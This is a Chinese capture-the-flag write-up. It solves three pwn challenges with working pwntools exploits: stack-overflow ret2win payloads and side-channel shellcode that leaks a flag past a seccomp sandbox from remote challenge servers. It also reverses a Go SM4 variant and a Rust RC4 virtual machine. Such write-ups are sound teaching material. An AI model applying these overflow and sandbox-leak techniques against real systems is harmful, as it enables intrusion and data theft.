# WP OF allkeyboard

# Pwn

# Floater Calculator

![](Snipaste_2026-11-15_11-54-40.png)

可以看到n位v5/v4，而n决定了我们后面backdoor的数据输入长度

![](Snipaste_2026-11-15_11-55-36.png)

至少也得0x410左右吧

`*(double *)_mm_cvtsi32_si128(LODWORD(v5)).m128i_i64) `

重点分析这里，先是把v5的32位原始数据取出来，然后把这32位数据放进XMM寄存器的低32位，接着按照64位整数读取，将64位数据重新解释成double，传给`checkDecimalPlaces`函数，但函数只接收float参数，所以又发生了一次double -> float转换

```c
_BOOL8 __fastcall checkDecimalPlaces(float a1)
{
  char s[72]; // [rsp+10h] [rbp-50h] BYREF
  char *v3; // [rsp+58h] [rbp-8h]

  snprintf(s, 0x40uLL, "%g", a1);
  v3 = strchr(s, 46);
  return !v3 || strlen(v3 + 1) <= 1;
}
```

这里是检查小数位只能有一位，但是v4没检查，所以保证第一个是只有1位，就好了



```
from pwn import *

context.log_level = 'debug'
context.arch = 'amd64'
context.os = 'linux'

p = process('./test')
e = ELF('./test')
# gdb.attach(p)

p=remote('115.231.235.113',30911)

win = 0x401256
ret = 0x40126F

p.recvuntil(b'> ')
p.sendline(b'1.5')

p.recvuntil(b'> ')
p.sendline(b'0.001')

payload  = b'A' * 0x408
payload += p64(ret)
payload += p64(win)
payload  = payload.ljust(1500, b'\x00')

p.send(payload)

p.interactive()
```



# F1 player

![Snipaste_2026-11-13_23-01-45.png](<../pictures/Snipaste_2026-11-13_23-01-45.png>)

## 先分析一下main函数

第一个是用于输入姓名的，主函数在mainFunc中

![Snipaste_2026-11-13_23-03-20.png](<../pictures/Snipaste_2026-11-13_23-03-20.png>)

可以发现，选项5中的read函数存在栈溢出：

![Snipaste_2026-11-13_23-04-32.png](<../pictures/Snipaste_2026-11-13_23-04-32.png>)

这里的v0是xmmword_404080 / 100 后的结果，所以我们让这个变量足够大就能栈溢出了，先看看修改这个变量的逻辑在哪儿

![Snipaste_2026-11-13_23-06-47.png](<../pictures/Snipaste_2026-11-13_23-06-47.png>)

可以发现，修改这个变量主要是在这几个函数中：

![Snipaste_2026-11-13_23-11-15.png](<../pictures/Snipaste_2026-11-13_23-11-15.png>)

结合这个函数，能知道xmmword_404080这个数字各个位的定义，这大概是个结构体，根据打印的字符串恢复结构体，先按 shift + f1打开Local Types窗口，然后Insert输入结构体定义：

```c
struct Driver {
    int speed;
    int skill;
    int energy;
    int points;
};
```

![Snipaste_2026-11-13_23-15-54.png](<../pictures/Snipaste_2026-11-13_23-15-54.png>)

然后按Y修改数据类型

![Snipaste_2026-11-13_23-18-07.png](<../pictures/Snipaste_2026-11-13_23-18-07.png>)

![Snipaste_2026-11-13_23-19-37.png](<../pictures/Snipaste_2026-11-13_23-19-37.png>)

可以看到初始状态，同时可以确定修改这个结构体的几个地方：

![Snipaste_2026-11-13_23-20-38.png](<../pictures/Snipaste_2026-11-13_23-20-38.png>)

同时通过运行程序，逐步搞清楚了每个函数的用处。所以我们现在需要train来获得skill和speed，接着再去race就能得大量的pts，同时每休息一次能获得三次训练的能量或者一次比赛的能量，所以我们大量的进行训练和比赛能得到大量的pts，最后用pts买大量的car parts，升我们的状态，最后再调用telemetry来快速升级状态

![Snipaste_2026-11-13_23-51-51.png](<../pictures/Snipaste_2026-11-13_23-51-51.png>)

也就是我们在调试过程中发现，消耗的points越多，后来可写的字节数越大，所以我们尽可能多的进行购买，最后就能达到我们需要的一个栈溢出的长度，

![Snipaste_2026-11-13_23-54-23.png](<../pictures/Snipaste_2026-11-13_23-54-23.png>)

![Snipaste_2026-11-13_23-56-49.png](<../pictures/Snipaste_2026-11-13_23-56-49.png>)

经过多次对值的调试，可以发现当qty为1000时能写入86字节长度的数据，此外，f12 查找字符串能看到binsh字符串，还有system函数，推测程序内部应该有调用system('/bin/sh')部分的代码，xrefs找到了这个代码，直接栈溢出修改rip为这个即可

![Snipaste_2026-11-13_23-58-41.png](<../pictures/Snipaste_2026-11-13_23-58-41.png>)

## exp

```python
from pwn import *

context.log_level = 'debug'
context.arch = 'amd64'
context.os = 'linux'

p = process('./test')
e=ELF('./test')
# p = remote('115.231.235.113',31124)

def menu():
    p.recvuntil(b'Choice> ')

def train(reps=100):
    menu()
    p.sendline(b'1')
    p.recvuntil(b'Training reps (1-100): ')
    p.sendline(str(reps).encode())

def rest():
    menu()
    p.sendline(b'3')

def race():
    menu()
    p.sendline(b'2')

def upgrade(part=1, qty=1):
    menu()
    p.sendline(b'4')
    p.recvuntil(b'Part> ')
    p.sendline(str(part).encode())
    p.recvuntil(b'Quantity> ')
    p.sendline(str(qty).encode())

def telemetry(payload=b''):
    menu()
    p.sendline(b'5')
    p.recvuntil(b'Data> ')
    p.send(payload)

p.recvuntil(b'Tell me your name> ')
p.sendline(b'AB')

# rest补能量, 然后3次train
for _ in range(12):
    rest()
    train(100)
    train(100)
    train(100)

for _ in range(20):
    rest()
    race()

upgrade(part=1, qty=1000)

# gdb.attach(p)
binsh=0x402004
ret=0x00000000401016
system=e.plt['system']
payload  = b'A' * 0x40+p64(0)
payload += p64(ret)+p64(0x401230)
telemetry(payload)

p.interactive()
```



---

# Reset

## 先看一下反汇编后的代码逻辑

![Snipaste_2026-11-14_10-12-31.png](<../pictures/Snipaste_2026-11-14_10-12-31.png>)

可以看到题目给0x500000的位置给了RWX的权限，后来的输入部分也是输入到这个bss上的code_buffer

![Snipaste_2026-11-14_10-13-20.png](<../pictures/Snipaste_2026-11-14_10-13-20.png>)

所以我们直接输入shellcode，程序绝对能执行，并且程序会将flag读取到rbp-0x120的位置，结合程序一开始的汇编代码：

```
sc=asm("""
lea  rsi, [rbp - 0x120]
mov  eax, 1
mov  edi, 1
mov  edx, 0x100
syscall
jmp  $
""")
```

![Snipaste_2026-11-14_10-33-04.png](<../pictures/Snipaste_2026-11-14_10-33-04.png>)

![Snipaste_2026-11-14_10-33-31.png](<../pictures/Snipaste_2026-11-14_10-33-31.png>)

可以看到这个write函数也是被沙箱给禁了的，并且install_filter函数将所有syscall都给禁止了，所以无法用任何常规的shellcode来打印出flag或者其他操作。

结合咨询AI，了解到可以通过侧信道来逐位爆破，也就是读到flag某一位后与猜测字符比较，如果猜对了就进入一个长循环，猜错了就立即崩溃，测量程序响应时间的长短即可知道正确与否

所以可以考虑侧信道攻击，这里的侧信道是崩溃侧信道，

```assembly
mov al, [rbp-0x120+{offset}]
test al, {1<<bit}
jz ok
mov qword ptr [0], 0
ok: jmp $
```

这个shellcode是先读flag第offset的字节，然后检测第bit位，如果位=0，就跳到ok代码块执行死循环挂起，否则写地址0，这会导致SIGSEGV，al是rax的低8位，只取一个字节，{1<<bit}是python计算好的立即数掩码，bit=0的话就是1，bit=1就是2，为3就是8，test al是按位与，如果检测出来这个位是0的话，就会执行 jump if zero，jmp $挂起，否则往地址0写8字节的0，由于地址0在用户态不可写，内核会触发SIGSEGV，进程就会被结束，故意触发崩溃，jmp \$ 会跳到自己，无限死循环，进程永远活着。

这里崩溃侧信道，当父进程等timeout都没等到崩溃的话，说明可以判定该位是 0 ，否则为1 

`r, _, _ = select.select([p.sock], [], [], 0.02)`，然后其中这个是用来判断当前连接是否还存活，用select检查p.sock是否可读，可读就存活，然后轮询最多1s，`byte = sum(1 << b for b in range(8) if results[i*8+b] == 1)` 这个是用来还原每字节的数据的，ThreadPoolExecutor会按照传入参数进行顺序存储，所以results[i*8+b]能保证按照每字节进行爆破，最后将爆破得到的每字节加起来就可以得到flag了。最后的结束条件就是当该字符为\x00或者}就结束。

select能同时监视多个文件描述符，如果r非空，说明socket有数据可读，否则代表崩溃。用select而不用recv是因为recv会无限阻塞，select能设置短超时，recv可能会消费数据，而select只是去探路，所以不会破坏接收到的数据

这里利用线程库是因为串行执行非常之慢，开多个线程能大幅度提高爆破速度

`XSWCTF{m@yB3_DouB4o_iS_Sm4Rt3R_ThAn_c0D3X!_449d5e3dfea4}`

![Snipaste_2026-11-14_10-11-24.png](<../pictures/Snipaste_2026-11-14_10-11-24.png>)

## exp

```python
from pwn import *
import time, select
from concurrent.futures import ThreadPoolExecutor

context.arch = 'amd64'
context.log_level = 'error'

def make_shellcode(offset, bit):
    return asm(f"""
        mov al, [rbp-0x120+{offset}]
        test al, {1<<bit}
        jz ok
        mov qword ptr [0], 0
        ok: jmp $
        """, arch='amd64'
    )

def leak_bit(args):
    offset, bit = args
    sc = make_shellcode(offset, bit)
    p = remote('172.21.46.12', 58555)
    try:
        p.recvuntil(b'Send shellcode length:')
        p.sendline(str(len(sc)).encode())
        p.send(sc)
        deadline = time.time() + 1.0
        while time.time() < deadline:
            r, _, _ = select.select([p.sock], [], [], 0.02)
            if r:
                return 1
        return 0
    except Exception:
        return 0
    finally:
        p.close()

N = 0x40
tasks = [(i, b) for i in range(N) for b in range(8)]
with ThreadPoolExecutor(max_workers=8) as a:
    results = list(a.map(leak_bit, tasks))

flag = b''
for i in range(N):
    byte = sum(1 << b for b in range(8) if results[i*8+b] == 1)
    flag += bytes([byte])
    print(f'[{i:02d}] {byte:#04x} {chr(byte)}  {flag}')
    if byte == 0 or b'}' in flag:
        break
print(flag)
```



---

# Reverse

# GoGoGo

## 先看一些基本信息：

![Snipaste_2026-11-14_12-14-13.png](<../pictures/Snipaste_2026-11-14_12-14-13.png>)

![Snipaste_2026-11-14_13-54-47.png](<../pictures/Snipaste_2026-11-14_13-54-47.png>)

![Snipaste_2026-11-14_13-56-21.png](<../pictures/Snipaste_2026-11-14_13-56-21.png>)

从DIE信息熵可以判断，程序并没有加壳

尝试运行一下：可以确定是一个flag的校验器

![Snipaste_2026-11-14_12-20-51.png](<../pictures/Snipaste_2026-11-14_12-20-51.png>)

用readelf读一下程序节头信息：
![Snipaste_2026-11-14_12-22-03.png](<../pictures/Snipaste_2026-11-14_12-22-03.png>)

可以发现.gosymtab之类的节头名，结合题目名，和DIE，可以推断这是一个用go语言写的elf文件

![Snipaste_2026-11-14_12-28-35.png](<../pictures/Snipaste_2026-11-14_12-28-35.png>)

用go来检测一下做最后的定论，确实是go语言写的。go语言会调用runtime.main然后最后调用main.main函数，先f12搜索看看能不能找到对应的程序输出Enter或者Wrong的位置，发现一个都搜不到，可能被加密了或者IDA没反汇编出来

![Snipaste_2026-11-14_13-23-35.png](<../pictures/Snipaste_2026-11-14_13-23-35.png>)

恢复符号的方法一个都用不了，并且符号表已经被抹除了。
![Snipaste_2026-11-14_14-08-59.png](<../pictures/Snipaste_2026-11-14_14-08-59.png>)

在data节找到了很多常量，还有一些类似结构体的数据结构，并且这些量都是指向0x49b2c0的，xrefs跳转到了0x49b2c0
下断点到0x49B2C0动态调试一下

![Snipaste_2026-11-14_14-23-34.png](<../pictures/Snipaste_2026-11-14_14-23-34.png>)

结合之前运行程序的结果，大概推断这里就是判断flag对不对后的两个大分支，并且根据 edi=1，大概率是输出函数，
根据这个反汇编的逻辑，输入函数大概率是jz上面的，所以下断点到049B46C，看一下内存。
![](Snipaste_2026-11-14_14-34-26.png)
这里就是判断用户输入是否和存储的flag一样的位置，现在测试下来是al=0，说明输入错误，然后就会跳进0x49b4e7执行打印Wrong的部分。这里我们set一下al的值，改为1，然后就能进入成功的分支，如图，rax为correct说明成功跳到正确分支

![](Snipaste_2026-11-14_14-39-40.png)
![](Snipaste_2026-11-14_14-42-10.png)

在成功分支的call函数里跳转后发现这里有很多数字，感觉很像加密里的一些常量。

在判断部分test al, al上方有个call sub_49b120，可能就是校验flag的一个函数，去分析一下:
![](Snipaste_2026-11-15_09-56-27.png)

![](Snipaste_2026-11-15_10-07-17.png)

这里可以发现，如果sub_49af00返回的是false，就会去执行loc_49b15c，然后直接return，感觉这个函数是一个检查什么东西的，如果不符合就不去执行接下来的步骤。去动态调试一下，看看这个0x49af00是做什么的
![](Snipaste_2026-11-15_10-15-35.png)

![](Snipaste_2026-11-15_10-16-32.png)

能看到这里rax是我们输入的值，而rbx是flag{，go语言的参数寄存器分别是rax，rbx，rcx，rdi，所以可以肯定，这里的0x403080是对我们的输入和flag{进行一个比较。我们切换输入试试，看看是不是和我们想的一样
![](Snipaste_2026-11-15_10-20-06.png)

调试过程中也可以发现，这里把我们的输入入栈了，所以可以更加肯定这个0x49af00的函数肯定是对我们输入进行校验的一个函数
![](Snipaste_2026-11-15_10-24-55.png)

可以看到这个函数确实对rax和rbx进行了一个比较
![](Snipaste_2026-11-15_10-29-34.png)
![](Snipaste_2026-11-15_10-30-58.png)

49af00内部调用了两次403080，第二次则是校验结束是不是以}结束的，因为我们的输入两个都满足，所以test dil, dil就会返回true，然后进入下面的对flag内部数据进行校验的逻辑。通过调试也可以看到rsi存放的是剥离了flag{}格式后的内部的数据，说明接下来就是对内部数据进行校验比对的环节了

可是这里调试下来发现还是跳到了af00的失败分支，再去看一下af00内部还会对什么进行校验
![](Snipaste_2026-11-15_10-39-00.png)

结合调试过程，发现cmp rbx, 0x20会比较内部数据的长度，所以内部还必须得是0x20也就是32字节
`flag{abcdefghijklmnopqrstuvwxyzabcdef}`
![](Snipaste_2026-11-15_10-45-19.png)

现在结果对了
![](Snipaste_2026-11-15_10-48-02.png)

校验通过，开始进入逐字节的比较flag的环节
![](Snipaste_2026-11-15_10-51-46.png)

首次执行时，loc_49b167会执行四次循环，将unk_5682d0的值存放在rsi上，然后edi存放这个unk_5682d0的rdx四个字节，再取unk_5682e0的值，接着edi的四个字节和unk_5682e0的rdx四个字节进行异或，然后存放在栈上。大概意思就是每四个字节的异或unk_5682d0和unk_5682e0
![](Snipaste_2026-11-15_10-53-26.png)

先记下来：unk_5682d0和unk_5682e0会每四字节异或相加后生成主密钥
![](Snipaste_2026-11-15_11-00-21.png)

可以发现这个是按小端序进行相加的
![](Snipaste_2026-11-15_11-03-50.png)

可以发现这里先是复制给rsp+0xb8的位置进行备份，然后又放在栈上，

![](Snipaste_2026-11-15_11-06-20.png)

这里的0x49a660的函数内部会执行四次这个循环，打开看这个unk_5682c0
![](Snipaste_2026-11-15_11-09-15.png)

AI发现以及上网搜索确认后，发现这里存的就是国密SM4的FK系统参数！推测这里的加密算法大概就是SM4
这里的四次循环是FK和主密钥进行四字节的异或

![](Snipaste_2026-11-15_11-10-51.png)

这里会执行32次循环，取了unk_568960的数据，每次按rax*4进行四字节取值，大概率是CK[32]数组，同时下面的lea r8, unk_568DA0和movzx edx, byte ptr [rdx+r8]会进行一个查S盒进行代换后再执行一次非线性变换。
```assembly
loc_49A6FB:
mov     edx, [rsp+rax*4+130h+var_94]
xor     edx, [rsp+rax*4+130h+var_90]
xor     edx, [rsp+rax*4+130h+var_8C]
lea     rsi, unk_568960
xor     edx, [rsi+rax*4]
mov     edi, edx
shr     edx, 18h
movzx   edx, dl
lea     r8, unk_568DA0
movzx   edx, byte ptr [rdx+r8]
shl     edx, 18h
mov     r9d, edi
shr     edi, 10h
movzx   edi, dil
movzx   edi, byte ptr [rdi+r8]
shl     edi, 10h
or      edi, edx
mov     edx, r9d
shr     r9d, 8
movzx   r9d, r9b
movzx   r9d, byte ptr [r9+r8]
shl     r9d, 8
or      r9d, edi
movzx   edx, dl
movzx   edx, byte ptr [rdx+r8]
or      r9d, edx
mov     edx, r9d
rol     r9d, 0Dh
xor     r9d, edx
rol     edx, 17h
xor     edx, r9d
xor     edx, [rsp+rax*4+130h+var_98]
nop
nop
mov     [rsp+rax*4+130h+var_118], edx
mov     [rsp+rax*4+130h+var_88], edx
inc     rax
```

这里执行的就是L-prime密钥扩展，用的循环左移位数是13和23(rol r9d, 0xdh，rol edx, 17h)
然后其中几步都是一些无关紧要的函数，sub_49ACC0这个正式进入加密函数
![](Snipaste_2026-11-15_11-29-20.png)

这里循环16次，将前16字节的明文和固定常量unk_5682f0进行异或，这里的5682f0应该是扩展SM4额外加的一个异或，暂时命名为KX

然后执行完16次后就放进SM4加密机里，就左侧这部分的逻辑，sub_49ab40里面大致浏览一下，是标准的SM4加密函数，应该不存在魔改
![](Snipaste_2026-11-15_11-38-07.png)

这里就是把后16字节明文放进var_68中
![](Snipaste_2026-11-15_11-38-53.png)

这里左侧是CBC链式反应，将刚刚第一步加密好的密文和第二块明文逐字节异或

![](Snipaste_2026-11-15_11-40-17.png)

这里再次调用了刚刚的那个加密函数，将刚才异或出来的第二块数据，再次SM4加密

最后将两块明文拼在一起
![](Snipaste_2026-11-15_11-41-59.png)

然后回到sub_49b120函数，最后这一块就是和flag进行比较了，unk_5684E0这个就是加密好的flag，我们利用刚刚得到各种参数进行一个魔改的SM4解密算法就能还原出flag了
目前的数据：

目标密文: 0x5684E0,
主密钥上半 KEY_A: 0x5682D0,
主密钥下半 KEY_B: 0x5682E0,
块异或密钥 KX: 0x5682F0,
SM4系统参数 FK: 0x5682C0,
SM4固定参数 CK: 0x568960,
S盒 SBOX: 0x568DA0

```python
import struct

d = open("challenge", "rb").read()
at = lambda va, n: d[va - 0x400000 : va - 0x400000 + n]

SBOX = list(at(0x568DA0, 256))                     # 自定义 S 盒 (256字节)
FK   = list(struct.unpack("<4I", at(0x5682C0, 16))) # 系统参数 FK (4个dword，小端)
CK   = list(struct.unpack("<32I", at(0x568960, 128)))# 固定参数 CK (32个dword，小端)
KX   = at(0x5682F0, 16)                            # 第一块异或的密钥
CT   = at(0x5684E0, 32)                            # 目标密文 (32字节)
A    = struct.unpack("<4I", at(0x5682D0, 16))      # 主密钥上半
B    = struct.unpack("<4I", at(0x5682E0, 16))      # 主密钥下半
M32  = 0xFFFFFFFF                                  # 32位掩码，防止溢出

# 循环左移 (对应汇编里的 rol 指令)
rol = lambda x, n: ((x << n) | (x >> (32 - n))) & M32

# 字节替换 (对应汇编里不断查 0x568DA0 S盒的过程)
tau = lambda a: (SBOX[a >> 24] << 24) | (SBOX[(a >> 16) & 255] << 16) | (SBOX[(a >> 8) & 255] << 8) | SBOX[a & 255]

# 线性变换 L (加密用，对应 rol 2, 10, 18, 24)
Te  = lambda x: (lambda b: b ^ rol(b, 2) ^ rol(b, 10) ^ rol(b, 18) ^ rol(b, 24))(tau(x))

# 线性变换 L' (密钥扩展用，对应 rol 13, 23)
Tk  = lambda x: (lambda b: b ^ rol(b, 13) ^ rol(b, 23))(tau(x))

# 字节异或运算
xor = lambda a, b: bytes(i ^ j for i, j in zip(a, b))

# 密钥扩展 (生成轮密钥)
# 拼装 Master Key：KEY_A ^ KEY_B
mk = struct.pack("<4I", *[(A[i] ^ B[i]) & M32 for i in range(4)])

# 初始 K 和 FK 异或
K = [struct.unpack("<I", mk[i*4:i*4+4])[0] ^ FK[i] for i in range(4)]

rk = []
# 32轮循环，生成 32 个轮密钥 (对应汇编里的 sub_49A660)
for i in range(32):
    K.append(K[0] ^ Tk(K[1] ^ K[2] ^ K[3] ^ CK[i]))
    K.pop(0)
    rk.append(K[-1])

def crypt(blk, keys):
    # 把 16 字节数据按“大端序”拆成 4 个 32 位整数
    X = list(struct.unpack(">4I", blk)) 
    for k in keys:
        # 32轮加密/解密核心逻辑 (对应 sub_49A820)
        X.append((X[0] ^ Te(X[1] ^ X[2] ^ X[3] ^ k)) & M32)
        X.pop(0)
    # 输出时按大端序重新打包成 16 字节 (对应 sub_49AB40 里的字节重排)
    return struct.pack(">4I", X[-1], X[-2], X[-3], X[-4])

# 解密函数：把轮密钥倒序传入即可 (SM4 特性)
D = lambda b: crypt(b, rk[::-1])

# 把 32 字节目标密文拆成两半
c0, c1 = CT[:16], CT[16:]

# 根据汇编逻辑推导出的逆运算公式：
# 明文前16字节 = 解密(C0) ^ KX
# 明文后16字节 = 解密(C1) ^ C0
body = xor(D(c0), KX) + xor(D(c1), c0)

# 拼接输出最终结果
print("flag{" + body.decode() + "}")
```

---

# pmv_tsur

## 先看一下基本信息

![](Snipaste_2026-11-15_13-14-02.png)

![](Snipaste_2026-11-15_13-16-11.png)

![](Snipaste_2026-11-15_13-18-13.png)

可以看到这里没有被加壳，并且DIE判断出来的语言是C语言。但是在strings查看的时候发现了很多rust的语句
![](Snipaste_2026-11-15_13-19-53.png)

所以可以断定这个程序是用Rust进行开发的，经过运行发现这个也是输入flag然后进行判断
在strings窗口里输入wrong，定位到程序输出的字符串，进行交叉引用找到main函数，sub_86D2

![](Snipaste_2026-11-15_13-24-15.png)

![](Snipaste_2026-11-15_13-28-19.png)

之后main函数的最后执行了一个判断，由此推定sub_9097可能是一个判断我们的输入和flag是否匹配的函数，大致猜测v33[v55]是存储我们输入的字符串的首地址，然后v40-v33是我们的输入的字符串的长度

![](Snipaste_2026-11-15_13-46-32.png)

![](Snipaste_2026-11-15_14-21-33.png)

![](Snipaste_2026-11-15_14-22-11.png)

在这个9097函数里能看到有一个循环，会把503c9中数据和0xa3进行逐字节异或，然后存储在v10数组里。
先写个程序跑一下看看v10的内容：
![](Snipaste_2026-11-15_14-34-41.png)

后续的while循环猜测是逐字节读取刚刚处理好的v10，然后这个v13是取出来的一个字节，如果小于0xe也就是13以内的话，就
![](Snipaste_2026-11-15_14-44-51.png)

![](Snipaste_2026-11-15_14-45-57.png)

就会去执行执行这个funcs_91c9中对应位置的函数，经过检索了解到这个是虚拟机执行指令的命令分发表，这个while循环就是在逐步解析205个字节数据进行命令的执行，开始逐个分析命令分发表

![](Snipaste_2026-11-15_14-55-00.png)

这里a1是主函数传来的v19（类似于虚拟机上下文）a2就是v10，a3是长度也就是205。先是从字节码数组中取出一个字节，然后对字节码指针进行+1的操作，最后将取出的字节压入栈中。这里大概是PUSH操作

看我们的v10中\x01还有\x04\x06用的比较多，可以先分析这些
![](Snipaste_2026-11-15_14-59-19.png)

这个是\x04对应的处理逻辑：先对a1进行一个判断，然后给出几个条件分支，大概率是Jmp，结合具体指令与AI的相关分析
```python
import sys

# 根据你的提示，字节码在文件偏移 0x503C9 处，长度 0xCD (205)，异或 0xA3
DATA_OFF = 0x503C9
LEN = 0xCD
XOR_KEY = 0xA3

# 根据你提供的表格建立指令集字典
OPCODE_TABLE = {
    0x00: ("HALT", 0),
    0x01: ("PUSH imm8", 1),
    0x02: ("XOR", 0),
    0x03: ("CMP-eq", 0),
    0x04: ("JZ rel16", 2),
    0x05: ("halt path", 0),
    0x06: ("RC4_INIT", 0),
    0x07: ("STOP", 0),
    0x08: ("SYS imm8", 1),
    0x09: ("SWAP", 0),
    0x0a: ("halt path", 0),
    0x0b: ("halt path", 0),
    0x0c: ("PUSH_INPUT", 0),
    0x0d: ("RC4_CRYPT", 0)
}

def load_program(path):
    data = open(path, "rb").read()
    return bytes(b ^ XOR_KEY for b in data[DATA_OFF:DATA_OFF + LEN])

def disassemble(code):
    """将 VM 字节码反汇编为可读的指令"""
    pc = 0
    output_lines = []
    
    while pc < len(code):
        opcode = code[pc]
        
        if opcode not in OPCODE_TABLE:
            output_lines.append(f"0x{pc:04X}:  {opcode:02X}            DB 0x{opcode:02X} (Unknown Opcode)")
            pc += 1
            continue
        
        mnemonic, op_len = OPCODE_TABLE[opcode]
        
        if op_len > 0:
            if pc + op_len >= len(code):
                output_lines.append(f"0x{pc:04X}:  {opcode:02X} {' '.join(f'{b:02X}' for b in code[pc+1:pc+1+op_len])}  {mnemonic} <Incomplete>")
                break
                
            if opcode == 0x01: # PUSH imm8
                operand = code[pc + 1]
                output_lines.append(f"0x{pc:04X}:  {opcode:02X} {operand:02X}         {mnemonic:<12} 0x{operand:02X}")
            elif opcode == 0x04: # JZ rel16
                lo = code[pc + 1]
                hi = code[pc + 2]
                disp = (hi << 8) | lo
                target = pc + 3 + disp # 如果跳转成立，目标地址
                output_lines.append(f"0x{pc:04X}:  {opcode:02X} {lo:02X} {hi:02X}      {mnemonic:<12} 0x{disp:04X} (Target: 0x{target:04X})")
            elif opcode == 0x08: # SYS imm8
                operand = code[pc + 1]
                output_lines.append(f"0x{pc:04X}:  {opcode:02X} {operand:02X}         {mnemonic:<12} 0x{operand:02X}")
            
            pc += (1 + op_len)
        
        # 处理无操作数的指令
        else:
            output_lines.append(f"0x{pc:04X}:  {opcode:02X}            {mnemonic}")
            pc += 1
            
            if opcode in (0x00, 0x07) and pc < len(code):
                output_lines.append("代码结束")

    return "\n".join(output_lines)

if __name__ == "__main__":
    vm_code = load_program("pmv_tsur")
    
    print("原始data:")
    print("    " + " ".join(f"{b:02X}" for b in vm_code))
    print("\n反汇编结果:")
    print(disassemble(vm_code))
```

根据脚本的输出:

```
0x0000:  01 78         PUSH imm8    0x78
0x0002:  01 73         PUSH imm8    0x73
0x0004:  01 77         PUSH imm8    0x77
0x0006:  01 5F         PUSH imm8    0x5F
0x0008:  01 6B         PUSH imm8    0x6B
0x000A:  01 65         PUSH imm8    0x65
0x000C:  01 79         PUSH imm8    0x79
0x000E:  01 5F         PUSH imm8    0x5F
0x0010:  01 32         PUSH imm8    0x32
0x0012:  01 30         PUSH imm8    0x30
0x0014:  01 32         PUSH imm8    0x32
0x0016:  01 36         PUSH imm8    0x36
0x0018:  01 0C         PUSH imm8    0x0C
0x001A:  0C            PUSH_INPUT
0x001B:  06            RC4_INIT
0x001C:  0D            RC4_CRYPT
0x001D:  01 6E         PUSH imm8    0x6E
0x001F:  03            CMP-eq
0x0020:  04 A9 00      JZ rel16     0x00A9 (Target: 0x00CC)
0x0023:  06            RC4_INIT
0x0024:  0D            RC4_CRYPT
0x0025:  01 53         PUSH imm8    0x53
0x0027:  03            CMP-eq
0x0028:  04 A1 00      JZ rel16     0x00A1 (Target: 0x00CC)
0x002B:  06            RC4_INIT
0x002C:  0D            RC4_CRYPT
0x002D:  01 EF         PUSH imm8    0xEF
0x002F:  03            CMP-eq
0x0030:  04 99 00      JZ rel16     0x0099 (Target: 0x00CC)
0x0033:  06            RC4_INIT
0x0034:  0D            RC4_CRYPT
0x0035:  01 B6         PUSH imm8    0xB6
0x0037:  03            CMP-eq
0x0038:  04 91 00      JZ rel16     0x0091 (Target: 0x00CC)
0x003B:  06            RC4_INIT
0x003C:  0D            RC4_CRYPT
0x003D:  01 FE         PUSH imm8    0xFE
0x003F:  03            CMP-eq
0x0040:  04 89 00      JZ rel16     0x0089 (Target: 0x00CC)
0x0043:  06            RC4_INIT
0x0044:  0D            RC4_CRYPT
0x0045:  01 D1         PUSH imm8    0xD1
0x0047:  03            CMP-eq
0x0048:  04 81 00      JZ rel16     0x0081 (Target: 0x00CC)
0x004B:  06            RC4_INIT
0x004C:  0D            RC4_CRYPT
0x004D:  01 F4         PUSH imm8    0xF4
0x004F:  03            CMP-eq
0x0050:  04 79 00      JZ rel16     0x0079 (Target: 0x00CC)
0x0053:  06            RC4_INIT
0x0054:  0D            RC4_CRYPT
0x0055:  01 EC         PUSH imm8    0xEC
0x0057:  03            CMP-eq
0x0058:  04 71 00      JZ rel16     0x0071 (Target: 0x00CC)
0x005B:  06            RC4_INIT
0x005C:  0D            RC4_CRYPT
0x005D:  01 3C         PUSH imm8    0x3C
0x005F:  03            CMP-eq
0x0060:  04 69 00      JZ rel16     0x0069 (Target: 0x00CC)
0x0063:  06            RC4_INIT
0x0064:  0D            RC4_CRYPT
0x0065:  01 61         PUSH imm8    0x61
0x0067:  03            CMP-eq
0x0068:  04 61 00      JZ rel16     0x0061 (Target: 0x00CC)
0x006B:  06            RC4_INIT
0x006C:  0D            RC4_CRYPT
0x006D:  01 C1         PUSH imm8    0xC1
0x006F:  03            CMP-eq
0x0070:  04 59 00      JZ rel16     0x0059 (Target: 0x00CC)
0x0073:  06            RC4_INIT
0x0074:  0D            RC4_CRYPT
0x0075:  01 D4         PUSH imm8    0xD4
0x0077:  03            CMP-eq
0x0078:  04 51 00      JZ rel16     0x0051 (Target: 0x00CC)
0x007B:  06            RC4_INIT
0x007C:  0D            RC4_CRYPT
0x007D:  01 74         PUSH imm8    0x74
0x007F:  03            CMP-eq
0x0080:  04 49 00      JZ rel16     0x0049 (Target: 0x00CC)
0x0083:  06            RC4_INIT
0x0084:  0D            RC4_CRYPT
0x0085:  01 6D         PUSH imm8    0x6D
0x0087:  03            CMP-eq
0x0088:  04 41 00      JZ rel16     0x0041 (Target: 0x00CC)
0x008B:  06            RC4_INIT
0x008C:  0D            RC4_CRYPT
0x008D:  01 6C         PUSH imm8    0x6C
0x008F:  03            CMP-eq
0x0090:  04 39 00      JZ rel16     0x0039 (Target: 0x00CC)
0x0093:  06            RC4_INIT
0x0094:  0D            RC4_CRYPT
0x0095:  01 35         PUSH imm8    0x35
0x0097:  03            CMP-eq
0x0098:  04 31 00      JZ rel16     0x0031 (Target: 0x00CC)
0x009B:  06            RC4_INIT
0x009C:  0D            RC4_CRYPT
0x009D:  01 8D         PUSH imm8    0x8D
0x009F:  03            CMP-eq
0x00A0:  04 29 00      JZ rel16     0x0029 (Target: 0x00CC)
0x00A3:  06            RC4_INIT
0x00A4:  0D            RC4_CRYPT
0x00A5:  01 04         PUSH imm8    0x04
0x00A7:  03            CMP-eq
0x00A8:  04 21 00      JZ rel16     0x0021 (Target: 0x00CC)
0x00AB:  06            RC4_INIT
0x00AC:  0D            RC4_CRYPT
0x00AD:  01 91         PUSH imm8    0x91
0x00AF:  03            CMP-eq
0x00B0:  04 19 00      JZ rel16     0x0019 (Target: 0x00CC)
0x00B3:  06            RC4_INIT
0x00B4:  0D            RC4_CRYPT
0x00B5:  01 1A         PUSH imm8    0x1A
0x00B7:  03            CMP-eq
0x00B8:  04 11 00      JZ rel16     0x0011 (Target: 0x00CC)
0x00BB:  06            RC4_INIT
0x00BC:  0D            RC4_CRYPT
0x00BD:  01 58         PUSH imm8    0x58
0x00BF:  03            CMP-eq
0x00C0:  04 09 00      JZ rel16     0x0009 (Target: 0x00CC)
0x00C3:  06            RC4_INIT
0x00C4:  0D            RC4_CRYPT
0x00C5:  01 41         PUSH imm8    0x41
0x00C7:  03            CMP-eq
0x00C8:  04 01 00      JZ rel16     0x0001 (Target: 0x00CC)
0x00CB:  07            STOP
代码结束
